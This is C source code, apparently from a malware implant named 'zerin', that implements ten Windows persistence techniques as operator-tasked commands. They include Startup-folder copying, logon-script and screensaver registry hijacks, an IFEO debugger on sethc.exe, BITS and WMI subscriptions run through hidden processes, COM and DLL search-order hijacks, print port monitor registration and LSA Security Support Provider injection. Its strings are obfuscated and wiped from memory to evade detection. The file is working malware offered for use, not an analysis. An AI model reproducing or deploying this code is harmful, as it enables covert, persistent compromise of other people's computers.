#include "zerin.h"
#include "obf_strings_gen.h"
#include <stdlib.h>
#include <string.h>
#include <stdio.h>

#ifdef _WIN32

#include <shlobj.h>  /* SHGetFolderPathA */

/* Validate a string contains no shell metacharacters (&|><^%!`\n\r) */
static int is_shell_safe(const char *s) {
    while (*s) {
        if (*s == '&' || *s == '|' || *s == '>' || *s == '<' ||
            *s == '^' || *s == '%' || *s == '!' || *s == '`' ||
            *s == '\'' || *s == '\n' || *s == '\r')
            return 0;
        s++;
    }
    return 1;
}

/* Validate a string is purely numeric digits */
static int is_numeric(const char *s) {
    if (!*s) return 0;
    while (*s) {
        if (*s < '0' || *s > '9') return 0;
        s++;
    }
    return 1;
}

/* Validate a string is a simple filename (no path separators or shell chars) */
static int is_simple_filename(const char *s) {
    if (!*s) return 0;
    while (*s) {
        if (*s == '\\' || *s == '/' || *s == ':' || *s == '*' ||
            *s == '?' || *s == '"' || *s == '<' || *s == '>' ||
            *s == '|' || *s == '&' || *s == '\n' || *s == '\r')
            return 0;
        s++;
    }
    return 1;
}

/* ------------------------------------------------------------------ */
/* 1. persist_startup — Copy exe to Startup folder (user-level)       */
/* ------------------------------------------------------------------ */
int cmd_persist_startup(const task_t *task, task_result_t *result, char *cwd) {
    char exe_path[MAX_PATH];
    char startup_dir[MAX_PATH];
    char dest_path[MAX_PATH];
    char filename_buf[64];
    const char *filename;

    obf_decrypt_to(OBF_ZERIN_UPDATE_EXE, filename_buf, sizeof(filename_buf));
    filename = filename_buf;

    (void)cwd;

    {
        DWORD path_len = GetModuleFileNameA(NULL, exe_path, MAX_PATH);
        if (path_len == 0 || path_len >= MAX_PATH) {
            obf_wipe(filename_buf, sizeof(filename_buf));
            result->success = false;
            result->error_code = (int32_t)GetLastError();
            result->error_message = _strdup("Failed to get module path");
            return -1;
        }
    }

    if (task->num_args >= 1 && task->args[0]) {
        if (!is_simple_filename(task->args[0])) {
            obf_wipe(filename_buf, sizeof(filename_buf));
            result->success = false;
            result->error_code = -1;
            result->error_message = _strdup("Invalid filename: must be a simple filename (no path separators)");
            return -1;
        }
        filename = task->args[0];
        obf_wipe(filename_buf, sizeof(filename_buf));
    }

    if (FAILED(SHGetFolderPathA(NULL, CSIDL_STARTUP, NULL, 0, startup_dir))) {
        result->success = false;
        result->error_code = -1;
        result->error_message = _strdup("Failed to get Startup folder path");
        return -1;
    }

    snprintf(dest_path, sizeof(dest_path), "%s\\%s", startup_dir, filename);

    if (!CopyFileA(exe_path, dest_path, FALSE)) {
        result->success = false;
        result->error_code = (int32_t)GetLastError();
        result->error_message = _strdup("Failed to copy exe to Startup folder");
        return -1;
    }

    obf_wipe(filename_buf, sizeof(filename_buf));
    char msg[512];
    snprintf(msg, sizeof(msg), "Copied to Startup folder: %s", dest_path);
    result->success = true;
    result->output = _strdup(msg);
    return 0;
}

/* ------------------------------------------------------------------ */
/* 2. persist_logonscript — UserInitMprLogonScript (user-level)       */
/* ------------------------------------------------------------------ */
int cmd_persist_logonscript(const task_t *task, task_result_t *result, char *cwd) {
    HKEY hkey = NULL;
    LONG status;
    char exe_path[MAX_PATH];
    char subkey_buf[64];
    char value_name_buf[64];
    const char *subkey;
    const char *value_name;

    obf_decrypt_to(OBF_ENVIRONMENT, subkey_buf, sizeof(subkey_buf));
    obf_decrypt_to(OBF_LOGON_SCRIPT, value_name_buf, sizeof(value_name_buf));
    subkey = subkey_buf;
    value_name = value_name_buf;

    (void)cwd;
    (void)task;

    {
        DWORD path_len = GetModuleFileNameA(NULL, exe_path, MAX_PATH);
        if (path_len == 0 || path_len >= MAX_PATH) {
            obf_wipe(subkey_buf, sizeof(subkey_buf));
            obf_wipe(value_name_buf, sizeof(value_name_buf));
            result->success = false;
            result->error_code = (int32_t)GetLastError();
            result->error_message = _strdup("Failed to get module path");
            return -1;
        }
    }

    status = RegOpenKeyExA(HKEY_CURRENT_USER, subkey, 0, KEY_WRITE, &hkey);
    if (status != ERROR_SUCCESS) {
        /* Key may not exist, try to create it */
        status = RegCreateKeyExA(HKEY_CURRENT_USER, subkey, 0, NULL,
                                 REG_OPTION_NON_VOLATILE, KEY_WRITE,
                                 NULL, &hkey, NULL);
        if (status != ERROR_SUCCESS) {
            obf_wipe(subkey_buf, sizeof(subkey_buf));
            obf_wipe(value_name_buf, sizeof(value_name_buf));
            result->success = false;
            result->error_code = (int32_t)status;
            result->error_message = _strdup("Failed to open/create Environment key");
            return -1;
        }
    }

    status = RegSetValueExA(hkey, value_name, 0, REG_SZ,
                            (const BYTE *)exe_path,
                            (DWORD)(strlen(exe_path) + 1));
    RegCloseKey(hkey);

    if (status != ERROR_SUCCESS) {
        obf_wipe(subkey_buf, sizeof(subkey_buf));
        obf_wipe(value_name_buf, sizeof(value_name_buf));
        result->success = false;
        result->error_code = (int32_t)status;
        result->error_message = _strdup("Failed to set logon script value");
        return -1;
    }

    char msg[512];
    snprintf(msg, sizeof(msg),
             "Logon script set: HKCU\\%s\\%s = %s",
             subkey, value_name, exe_path);
    obf_wipe(subkey_buf, sizeof(subkey_buf));
    obf_wipe(value_name_buf, sizeof(value_name_buf));
    result->success = true;
    result->output = _strdup(msg);
    return 0;
}

/* ------------------------------------------------------------------ */
/* 3. persist_screensaver — Screensaver hijack (user-level)           */
/* ------------------------------------------------------------------ */
int cmd_persist_screensaver(const task_t *task, task_result_t *result, char *cwd) {
    HKEY hkey = NULL;
    LONG status;
    char exe_path[MAX_PATH];
    char subkey_buf[64];
    const char *subkey;
    const char *timeout = "900";

    obf_decrypt_to(OBF_DESKTOP_PATH, subkey_buf, sizeof(subkey_buf));
    subkey = subkey_buf;

    (void)cwd;

    {
        DWORD path_len = GetModuleFileNameA(NULL, exe_path, MAX_PATH);
        if (path_len == 0 || path_len >= MAX_PATH) {
            obf_wipe(subkey_buf, sizeof(subkey_buf));
            result->success = false;
            result->error_code = (int32_t)GetLastError();
            result->error_message = _strdup("Failed to get module path");
            return -1;
        }
    }

    if (task->num_args >= 1 && task->args[0])
        timeout = task->args[0];

    /* Validate timeout is purely numeric */
    if (!is_numeric(timeout)) {
        obf_wipe(subkey_buf, sizeof(subkey_buf));
        result->success = false;
        result->error_code = -1;
        result->error_message = _strdup("Invalid timeout: must be numeric");
        return -1;
    }

    status = RegOpenKeyExA(HKEY_CURRENT_USER, subkey, 0, KEY_WRITE, &hkey);
    if (status != ERROR_SUCCESS) {
        result->success = false;
        result->error_code = (int32_t)status;
        result->error_message = _strdup("Failed to open Desktop key");
        return -1;
    }

    /* Set SCRNSAVE.EXE */
    {
        char scrn_buf[32], ssa_buf[32], sst_buf[32];
        obf_decrypt_to(OBF_SCRNSAVE, scrn_buf, sizeof(scrn_buf));
        obf_decrypt_to(OBF_SCREEN_SAVE_ACTIVE, ssa_buf, sizeof(ssa_buf));
        obf_decrypt_to(OBF_SCREEN_SAVE_TIMEOUT, sst_buf, sizeof(sst_buf));

        status = RegSetValueExA(hkey, scrn_buf, 0, REG_SZ,
                                (const BYTE *)exe_path,
                                (DWORD)(strlen(exe_path) + 1));
        if (status != ERROR_SUCCESS) {
            obf_wipe(scrn_buf, sizeof(scrn_buf));
            obf_wipe(ssa_buf, sizeof(ssa_buf));
            obf_wipe(sst_buf, sizeof(sst_buf));
            obf_wipe(subkey_buf, sizeof(subkey_buf));
            RegCloseKey(hkey);
            result->success = false;
            result->error_code = (int32_t)status;
            result->error_message = _strdup("ERR 301: reg write");
            return -1;
        }

        /* Enable screensaver */
        RegSetValueExA(hkey, ssa_buf, 0, REG_SZ,
                       (const BYTE *)"1", 2);

        /* Set timeout */
        RegSetValueExA(hkey, sst_buf, 0, REG_SZ,
                       (const BYTE *)timeout,
                       (DWORD)(strlen(timeout) + 1));

        obf_wipe(scrn_buf, sizeof(scrn_buf));
        obf_wipe(ssa_buf, sizeof(ssa_buf));
        obf_wipe(sst_buf, sizeof(sst_buf));
    }

    RegCloseKey(hkey);

    obf_wipe(subkey_buf, sizeof(subkey_buf));
    char msg[512];
    snprintf(msg, sizeof(msg),
             "Screensaver hijack set: %s (timeout: %s sec)", exe_path, timeout);
    result->success = true;
    result->output = _strdup(msg);
    return 0;
}

/* ------------------------------------------------------------------ */
/* 4. persist_ifeo — Image File Execution Options debugger (admin)    */
/* ------------------------------------------------------------------ */
int cmd_persist_ifeo(const task_t *task, task_result_t *result, char *cwd) {
    HKEY hkey = NULL;
    LONG status;
    char exe_path[MAX_PATH];
    char subkey[512];
    char ifeo_base[128];
    char target_buf[64];
    obf_decrypt_to(OBF_SETHC_EXE, target_buf, sizeof(target_buf));
    const char *target = target_buf;

    (void)cwd;

    {
        DWORD path_len = GetModuleFileNameA(NULL, exe_path, MAX_PATH);
        if (path_len == 0 || path_len >= MAX_PATH) {
            obf_wipe(target_buf, sizeof(target_buf));
            result->success = false;
            result->error_code = (int32_t)GetLastError();
            result->error_message = _strdup("Failed to get module path");
            return -1;
        }
    }

    if (task->num_args >= 1 && task->args[0]) {
        target = task->args[0];
        obf_wipe(target_buf, sizeof(target_buf));
    }

    /* Validate custom target is a simple filename (no path traversal) */
    if (task->num_args >= 1 && task->args[0]) {
        if (!is_simple_filename(target)) {
            result->success = false;
            result->error_code = -1;
            result->error_message = _strdup("ERR 302: invalid target (simple filename required)");
            return -1;
        }
    }

    obf_decrypt_to(OBF_SETHC_IFEO, ifeo_base, sizeof(ifeo_base));
    /* Extract the base path (up to sethc.exe) and rebuild if custom target */
    if (task->num_args >= 1 && task->args[0]) {
        /* Build path for custom target */
        char *last_sep = strrchr(ifeo_base, '\\');
        if (last_sep) {
            *(last_sep + 1) = '\0';
            snprintf(subkey, sizeof(subkey), "%s%s", ifeo_base, target);
        } else {
            snprintf(subkey, sizeof(subkey), "%s", ifeo_base);
        }
    } else {
        strncpy(subkey, ifeo_base, sizeof(subkey) - 1);
        subkey[sizeof(subkey) - 1] = '\0';
    }
    obf_wipe(ifeo_base, sizeof(ifeo_base));

    status = RegCreateKeyExA(HKEY_LOCAL_MACHINE, subkey, 0, NULL,
                             REG_OPTION_NON_VOLATILE, KEY_WRITE,
                             NULL, &hkey, NULL);
    if (status != ERROR_SUCCESS) {
        result->success = false;
        result->error_code = (int32_t)status;
        result->error_message = _strdup("Failed to create IFEO key (need elevation)");
        return -1;
    }

    char dbg_buf[32];
    obf_decrypt_to(OBF_DEBUGGER, dbg_buf, sizeof(dbg_buf));
    status = RegSetValueExA(hkey, dbg_buf, 0, REG_SZ,
                            (const BYTE *)exe_path,
                            (DWORD)(strlen(exe_path) + 1));
    obf_wipe(dbg_buf, sizeof(dbg_buf));
    RegCloseKey(hkey);

    if (status != ERROR_SUCCESS) {
        result->success = false;
        result->error_code = (int32_t)status;
        result->error_message = _strdup("Failed to set Debugger value");
        return -1;
    }

    char msg[512];
    snprintf(msg, sizeof(msg),
             "IFEO debugger set: HKLM\\...\\%s\\Debugger = %s",
             target, exe_path);
    result->success = true;
    result->output = _strdup(msg);
    return 0;
}

/* ------------------------------------------------------------------ */
/* 5. persist_bits — BITS job with notification command (user-level)   */
/* ------------------------------------------------------------------ */
int cmd_persist_bits(const task_t *task, task_result_t *result, char *cwd) {
    char exe_path[MAX_PATH];
    char cmd_line[2048];
    char job_name_buf[64];
    const char *job_name;

    obf_decrypt_to(OBF_ZERIN_TRANSFER, job_name_buf, sizeof(job_name_buf));
    job_name = job_name_buf;
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    DWORD exit_code;

    (void)cwd;

    {
        DWORD path_len = GetModuleFileNameA(NULL, exe_path, MAX_PATH);
        if (path_len == 0 || path_len >= MAX_PATH) {
            result->success = false;
            result->error_code = (int32_t)GetLastError();
            result->error_message = _strdup("Failed to get module path");
            return -1;
        }
    }

    if (task->num_args >= 1 && task->args[0]) {
        job_name = task->args[0];
        obf_wipe(job_name_buf, sizeof(job_name_buf));
    }

    /* Validate job_name contains no shell metacharacters */
    if (!is_shell_safe(job_name)) {
        obf_wipe(job_name_buf, sizeof(job_name_buf));
        result->success = false;
        result->error_code = -1;
        result->error_message = _strdup("Invalid job name: contains shell metacharacters");
        return -1;
    }

    /* Chain bitsadmin commands: create, addfile (dummy), set notify cmd, set timeouts, resume */
    {
        char bits_fmt[1024];
        obf_decrypt_to(OBF_BITS_CHAIN_FMT, bits_fmt, sizeof(bits_fmt));
        snprintf(cmd_line, sizeof(cmd_line), bits_fmt,
                 job_name, job_name, job_name, exe_path, job_name, job_name, job_name);
        obf_wipe(bits_fmt, sizeof(bits_fmt));
    }

    memset(&si, 0, sizeof(si));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    memset(&pi, 0, sizeof(pi));

    if (!CreateProcessA(NULL, cmd_line, NULL, NULL, FALSE,
                        CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        result->success = false;
        result->error_code = (int32_t)GetLastError();
        result->error_message = _strdup("ERR 303: process create");
        return -1;
    }

    WaitForSingleObject(pi.hProcess, 30000);
    GetExitCodeProcess(pi.hProcess, &exit_code);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);

    if (exit_code != 0) {
        obf_wipe(job_name_buf, sizeof(job_name_buf));
        char errmsg[256];
        snprintf(errmsg, sizeof(errmsg),
                 "ERR 304: exit code %lu",
                 (unsigned long)exit_code);
        result->success = false;
        result->error_code = (int32_t)exit_code;
        result->error_message = _strdup(errmsg);
        return -1;
    }

    char msg[512];
    snprintf(msg, sizeof(msg),
             "BITS job '%s' created with notify command: %s",
             job_name, exe_path);
    obf_wipe(job_name_buf, sizeof(job_name_buf));
    result->success = true;
    result->output = _strdup(msg);
    return 0;
}

/* ------------------------------------------------------------------ */
/* 6. persist_com — COM object hijack via InProcServer32 (user-level) */
/* ------------------------------------------------------------------ */
int cmd_persist_com(const task_t *task, task_result_t *result, char *cwd) {
    HKEY hkey = NULL;
    LONG status;
    char exe_path[MAX_PATH];
    char subkey[512];
    /* Default: hijack CLSID for MruPidlList (explorer.exe loads it) */
    const char *clsid = "{42aedc87-2188-41fd-b9a3-0c966feab6b5}";

    (void)cwd;

    {
        DWORD path_len = GetModuleFileNameA(NULL, exe_path, MAX_PATH);
        if (path_len == 0 || path_len >= MAX_PATH) {
            result->success = false;
            result->error_code = (int32_t)GetLastError();
            result->error_message = _strdup("Failed to get module path");
            return -1;
        }
    }

    if (task->num_args >= 1 && task->args[0])
        clsid = task->args[0];

    /* Validate CLSID format: {XXXXXXXX-XXXX-XXXX-XXXX-XXXXXXXXXXXX} */
    if (task->num_args >= 1 && task->args[0]) {
        const char *c = clsid;
        int valid = 1;
        /* Must be exactly 38 chars: {8-4-4-4-12} */
        if (strlen(c) != 38 || c[0] != '{' || c[37] != '}' ||
            c[9] != '-' || c[14] != '-' || c[19] != '-' || c[24] != '-') {
            valid = 0;
        } else {
            /* Check hex chars at expected positions */
            for (int ci = 1; ci < 37 && valid; ci++) {
                if (ci == 9 || ci == 14 || ci == 19 || ci == 24) continue;
                char ch = c[ci];
                if (!((ch >= '0' && ch <= '9') || (ch >= 'a' && ch <= 'f') ||
                      (ch >= 'A' && ch <= 'F'))) {
                    valid = 0;
                }
            }
        }
        if (!valid) {
            result->success = false;
            result->error_code = -1;
            result->error_message = _strdup("Invalid CLSID format (expected {XXXXXXXX-XXXX-XXXX-XXXX-XXXXXXXXXXXX})");
            return -1;
        }
        snprintf(subkey, sizeof(subkey),
                 "Software\\Classes\\CLSID\\%s\\InProcServer32", clsid);
    } else {
        obf_decrypt_to(OBF_COM_CLSID_PATH, subkey, sizeof(subkey));
    }

    status = RegCreateKeyExA(HKEY_CURRENT_USER, subkey, 0, NULL,
                             REG_OPTION_NON_VOLATILE, KEY_WRITE,
                             NULL, &hkey, NULL);
    if (status != ERROR_SUCCESS) {
        result->success = false;
        result->error_code = (int32_t)status;
        result->error_message = _strdup("Failed to create COM hijack key");
        return -1;
    }

    /* Set default value to our DLL/exe path */
    status = RegSetValueExA(hkey, NULL, 0, REG_SZ,
                            (const BYTE *)exe_path,
                            (DWORD)(strlen(exe_path) + 1));
    if (status == ERROR_SUCCESS) {
        /* Set threading model */
        char tm_buf[32];
        obf_decrypt_to(OBF_THREADING_MODEL, tm_buf, sizeof(tm_buf));
        const char *model = "Both";
        RegSetValueExA(hkey, tm_buf, 0, REG_SZ,
                       (const BYTE *)model,
                       (DWORD)(strlen(model) + 1));
        obf_wipe(tm_buf, sizeof(tm_buf));
    }

    RegCloseKey(hkey);

    if (status != ERROR_SUCCESS) {
        result->success = false;
        result->error_code = (int32_t)status;
        result->error_message = _strdup("Failed to set COM InProcServer32 value");
        return -1;
    }

    char msg[512];
    snprintf(msg, sizeof(msg),
             "COM hijack set: HKCU\\...\\%s\\InProcServer32 = %s",
             clsid, exe_path);
    result->success = true;
    result->output = _strdup(msg);
    return 0;
}

/* ------------------------------------------------------------------ */
/* 7. persist_dllhijack — DLL search order hijack (user-level)        */
/* ------------------------------------------------------------------ */
int cmd_persist_dllhijack(const task_t *task, task_result_t *result, char *cwd) {
    char exe_path[MAX_PATH];
    char dest_path[MAX_PATH];
    const char *target_dir = NULL;
    char dll_name_buf[32];
    obf_decrypt_to(OBF_VERSION_DLL, dll_name_buf, sizeof(dll_name_buf));
    const char *dll_name = dll_name_buf;

    (void)cwd;

    {
        DWORD path_len = GetModuleFileNameA(NULL, exe_path, MAX_PATH);
        if (path_len == 0 || path_len >= MAX_PATH) {
            result->success = false;
            result->error_code = (int32_t)GetLastError();
            result->error_message = _strdup("Failed to get module path");
            return -1;
        }
    }

    /* args[0] = target directory, args[1] = dll name */
    if (task->num_args >= 1 && task->args[0])
        target_dir = task->args[0];
    else {
        result->success = false;
        result->error_code = -1;
        result->error_message = _strdup("bad args: <target_dir> [dll_name]");
        return -1;
    }

    if (task->num_args >= 2 && task->args[1]) {
        dll_name = task->args[1];
        obf_wipe(dll_name_buf, sizeof(dll_name_buf));
    }

    snprintf(dest_path, sizeof(dest_path), "%s\\%s", target_dir, dll_name);

    if (!CopyFileA(exe_path, dest_path, FALSE)) {
        result->success = false;
        result->error_code = (int32_t)GetLastError();
        result->error_message = _strdup("Failed to copy file for DLL hijack");
        return -1;
    }

    char msg[512];
    snprintf(msg, sizeof(msg),
             "DLL hijack placed: %s (source: %s)", dest_path, exe_path);
    result->success = true;
    result->output = _strdup(msg);
    return 0;
}

/* ------------------------------------------------------------------ */
/* 8. persist_wmi — WMI event subscription via PowerShell (admin)     */
/* ------------------------------------------------------------------ */
int cmd_persist_wmi(const task_t *task, task_result_t *result, char *cwd) {
    char exe_path[MAX_PATH];
    char cmd_line[4096];
    char sub_name_buf[64];
    const char *sub_name;

    obf_decrypt_to(OBF_ZERIN_WMI, sub_name_buf, sizeof(sub_name_buf));
    sub_name = sub_name_buf;
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    DWORD exit_code;

    (void)cwd;

    {
        DWORD path_len = GetModuleFileNameA(NULL, exe_path, MAX_PATH);
        if (path_len == 0 || path_len >= MAX_PATH) {
            result->success = false;
            result->error_code = (int32_t)GetLastError();
            result->error_message = _strdup("Failed to get module path");
            return -1;
        }
    }

    if (task->num_args >= 1 && task->args[0]) {
        sub_name = task->args[0];
        obf_wipe(sub_name_buf, sizeof(sub_name_buf));
    }

    /* Validate sub_name is shell-safe (no injection into PowerShell) */
    if (!is_shell_safe(sub_name)) {
        result->success = false;
        result->error_code = -1;
        result->error_message = _strdup("Invalid subscription name: contains shell metacharacters");
        return -1;
    }
    /* Also reject PowerShell-specific injection chars */
    {
        const char *p = sub_name;
        while (*p) {
            if (*p == '$' || *p == '(' || *p == ')' || *p == '{' ||
                *p == '}' || *p == ';' || *p == '"') {
                result->success = false;
                result->error_code = -1;
                result->error_message = _strdup("ERR 305: invalid name (metacharacters)");
                return -1;
            }
            p++;
        }
    }

    /* Escape backslashes in exe_path for PowerShell */
    char ps_path[MAX_PATH * 2];
    {
        size_t j = 0;
        for (size_t i = 0; exe_path[i] && j < sizeof(ps_path) - 2; i++) {
            if (exe_path[i] == '\\') {
                ps_path[j++] = '\\';
                ps_path[j++] = '\\';
            } else {
                ps_path[j++] = exe_path[i];
            }
        }
        ps_path[j] = '\0';
    }

    {
        char ps_prefix[128];
        obf_decrypt_to(OBF_WMI_PS_FMT, ps_prefix, sizeof(ps_prefix));
        snprintf(cmd_line, sizeof(cmd_line),
                 "%s"
                 "$filter = Set-WmiInstance -Namespace root\\subscription "
                 "-Class __EventFilter -Arguments @{"
                 "Name='%s';"
                 "EventNamespace='root\\cimv2';"
                 "QueryLanguage='WQL';"
                 "Query='SELECT * FROM __InstanceModificationEvent WITHIN 60 "
                 "WHERE TargetInstance ISA \\\"Win32_PerfFormattedData_PerfOS_System\\\"'"
                 "}; "
                 "$consumer = Set-WmiInstance -Namespace root\\subscription "
                 "-Class CommandLineEventConsumer -Arguments @{"
                 "Name='%s';"
                 "CommandLineTemplate='%s'"
                 "}; "
                 "Set-WmiInstance -Namespace root\\subscription "
                 "-Class __FilterToConsumerBinding -Arguments @{"
                 "Filter=$filter;"
                 "Consumer=$consumer"
                 "}\"",
                 ps_prefix, sub_name, sub_name, ps_path);
        obf_wipe(ps_prefix, sizeof(ps_prefix));
    }

    memset(&si, 0, sizeof(si));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    memset(&pi, 0, sizeof(pi));

    if (!CreateProcessA(NULL, cmd_line, NULL, NULL, FALSE,
                        CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        result->success = false;
        result->error_code = (int32_t)GetLastError();
        result->error_message = _strdup("ERR 306: process create");
        return -1;
    }

    WaitForSingleObject(pi.hProcess, 30000);
    GetExitCodeProcess(pi.hProcess, &exit_code);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);

    if (exit_code != 0) {
        obf_wipe(sub_name_buf, sizeof(sub_name_buf));
        result->success = false;
        result->error_code = (int32_t)exit_code;
        result->error_message = _strdup("ERR 307: subscription failed (need elevation)");
        return -1;
    }

    char msg[512];
    snprintf(msg, sizeof(msg),
             "WMI event subscription '%s' created: %s", sub_name, exe_path);
    obf_wipe(sub_name_buf, sizeof(sub_name_buf));
    result->success = true;
    result->output = _strdup(msg);
    return 0;
}

/* ------------------------------------------------------------------ */
/* 9. persist_portmon — Port monitor DLL registration (admin)         */
/* ------------------------------------------------------------------ */
int cmd_persist_portmon(const task_t *task, task_result_t *result, char *cwd) {
    HKEY hkey = NULL;
    LONG status;
    char exe_path[MAX_PATH];
    char subkey[512];
    char monitor_name_buf[64];
    const char *monitor_name;

    obf_decrypt_to(OBF_ZERIN_PORT, monitor_name_buf, sizeof(monitor_name_buf));
    monitor_name = monitor_name_buf;

    (void)cwd;

    {
        DWORD path_len = GetModuleFileNameA(NULL, exe_path, MAX_PATH);
        if (path_len == 0 || path_len >= MAX_PATH) {
            result->success = false;
            result->error_code = (int32_t)GetLastError();
            result->error_message = _strdup("Failed to get module path");
            return -1;
        }
    }

    if (task->num_args >= 1 && task->args[0]) {
        monitor_name = task->args[0];
        obf_wipe(monitor_name_buf, sizeof(monitor_name_buf));
    }

    {
        char pm_base[128];
        obf_decrypt_to(OBF_PRINT_MONITORS, pm_base, sizeof(pm_base));
        snprintf(subkey, sizeof(subkey), "%s\\%s", pm_base, monitor_name);
        obf_wipe(pm_base, sizeof(pm_base));
    }

    status = RegCreateKeyExA(HKEY_LOCAL_MACHINE, subkey, 0, NULL,
                             REG_OPTION_NON_VOLATILE, KEY_WRITE,
                             NULL, &hkey, NULL);
    if (status != ERROR_SUCCESS) {
        result->success = false;
        result->error_code = (int32_t)status;
        result->error_message = _strdup("Failed to create port monitor key (need elevation)");
        return -1;
    }

    char drv_buf[32];
    obf_decrypt_to(OBF_DRIVER, drv_buf, sizeof(drv_buf));
    status = RegSetValueExA(hkey, drv_buf, 0, REG_SZ,
                            (const BYTE *)exe_path,
                            (DWORD)(strlen(exe_path) + 1));
    obf_wipe(drv_buf, sizeof(drv_buf));
    RegCloseKey(hkey);

    if (status != ERROR_SUCCESS) {
        result->success = false;
        result->error_code = (int32_t)status;
        result->error_message = _strdup("Failed to set port monitor Driver value");
        return -1;
    }

    obf_wipe(monitor_name_buf, sizeof(monitor_name_buf));
    char msg[512];
    snprintf(msg, sizeof(msg),
             "Port monitor '%s' registered: HKLM\\...\\Print\\Monitors\\%s\\Driver = %s",
             monitor_name, monitor_name, exe_path);
    result->success = true;
    result->output = _strdup(msg);
    return 0;
}

/* ------------------------------------------------------------------ */
/* 10. persist_ssp — Security Support Provider DLL (admin)            */
/* ------------------------------------------------------------------ */
int cmd_persist_ssp(const task_t *task, task_result_t *result, char *cwd) {
    HKEY hkey = NULL;
    LONG status;
    char exe_path[MAX_PATH];
    char subkey_buf[128];
    char value_name_buf[64];
    const char *subkey;
    const char *value_name;

    obf_decrypt_to(OBF_LSA_PATH, subkey_buf, sizeof(subkey_buf));
    obf_decrypt_to(OBF_SECURITY_PACKAGES, value_name_buf, sizeof(value_name_buf));
    subkey = subkey_buf;
    value_name = value_name_buf;

    (void)cwd;
    (void)task;

    {
        DWORD path_len = GetModuleFileNameA(NULL, exe_path, MAX_PATH);
        if (path_len == 0 || path_len >= MAX_PATH) {
            result->success = false;
            result->error_code = (int32_t)GetLastError();
            result->error_message = _strdup("Failed to get module path");
            return -1;
        }
    }

    /* Read existing Security Packages value, append our DLL */
    status = RegOpenKeyExA(HKEY_LOCAL_MACHINE, subkey, 0,
                           KEY_READ | KEY_WRITE, &hkey);
    if (status != ERROR_SUCCESS) {
        obf_wipe(subkey_buf, sizeof(subkey_buf));
        obf_wipe(value_name_buf, sizeof(value_name_buf));
        result->success = false;
        result->error_code = (int32_t)status;
        result->error_message = _strdup("Failed to open LSA key (need elevation)");
        return -1;
    }

    /* Read existing multi-string value */
    DWORD data_type = 0;
    DWORD data_size = 0;
    status = RegQueryValueExA(hkey, value_name, NULL, &data_type, NULL, &data_size);

    char *new_data = NULL;
    DWORD new_size = 0;

    if (status == ERROR_SUCCESS && data_type == REG_MULTI_SZ && data_size > 2) {
        /* Append our path to existing list */
        /* Multi-string: str1\0str2\0...\0\0 */
        DWORD exe_len = (DWORD)strlen(exe_path);
        new_size = data_size + exe_len + 1;
        new_data = (char *)calloc(new_size + 2, 1);  /* +2 for safety */
        if (!new_data) {
            RegCloseKey(hkey);
            obf_wipe(subkey_buf, sizeof(subkey_buf));
            obf_wipe(value_name_buf, sizeof(value_name_buf));
            result->success = false;
            result->error_code = -1;
            result->error_message = _strdup("Memory allocation failed");
            return -1;
        }

        /* Read existing data into temp buffer first to validate */
        char *raw = (char *)calloc(data_size + 1, 1);
        if (!raw) {
            free(new_data);
            RegCloseKey(hkey);
            obf_wipe(subkey_buf, sizeof(subkey_buf));
            obf_wipe(value_name_buf, sizeof(value_name_buf));
            result->success = false;
            result->error_code = -1;
            result->error_message = _strdup("Memory allocation failed");
            return -1;
        }
        RegQueryValueExA(hkey, value_name, NULL, NULL,
                         (BYTE *)raw, &data_size);

        /* Rebuild multi-string: copy existing entries, check for duplicate,
         * then append our entry. This avoids fragile backwards-walking. */
        DWORD out_pos = 0;
        int already_present = 0;
        const char *scan = raw;
        while (scan < raw + data_size && *scan) {
            size_t slen = strlen(scan);
            if (strcmp(scan, exe_path) == 0)
                already_present = 1;
            /* Bounds check: ensure copy fits */
            if (out_pos + slen + 1 > new_size) break;
            memcpy(new_data + out_pos, scan, slen + 1);
            out_pos += (DWORD)(slen + 1);
            scan += slen + 1;
        }
        free(raw);

        if (already_present) {
            free(new_data);
            RegCloseKey(hkey);
            obf_wipe(subkey_buf, sizeof(subkey_buf));
            obf_wipe(value_name_buf, sizeof(value_name_buf));
            char msg[512];
            snprintf(msg, sizeof(msg),
                     "SSP already registered: %s", exe_path);
            result->success = true;
            result->output = _strdup(msg);
            return 0;
        }

        /* Append our entry + double-null terminator */
        memcpy(new_data + out_pos, exe_path, exe_len);
        out_pos += exe_len;
        new_data[out_pos++] = '\0';
        new_data[out_pos++] = '\0';
        new_size = out_pos;
    } else {
        /* Create new multi-string with just our entry */
        new_size = (DWORD)strlen(exe_path) + 2;
        new_data = (char *)calloc(new_size + 1, 1);
        if (!new_data) {
            RegCloseKey(hkey);
            obf_wipe(subkey_buf, sizeof(subkey_buf));
            obf_wipe(value_name_buf, sizeof(value_name_buf));
            result->success = false;
            result->error_code = -1;
            result->error_message = _strdup("Memory allocation failed");
            return -1;
        }
        memcpy(new_data, exe_path, strlen(exe_path));
        /* Double null terminator already set by calloc */
    }

    status = RegSetValueExA(hkey, value_name, 0, REG_MULTI_SZ,
                            (const BYTE *)new_data, new_size);
    free(new_data);
    RegCloseKey(hkey);
    obf_wipe(subkey_buf, sizeof(subkey_buf));
    obf_wipe(value_name_buf, sizeof(value_name_buf));

    if (status != ERROR_SUCCESS) {
        result->success = false;
        result->error_code = (int32_t)status;
        result->error_message = _strdup("Failed to write Security Packages value");
        return -1;
    }
    char msg[512];
    snprintf(msg, sizeof(msg),
             "SSP registered: added %s to HKLM\\...\\Lsa\\Security Packages",
             exe_path);
    result->success = true;
    result->output = _strdup(msg);
    return 0;
}

#endif /* _WIN32 */
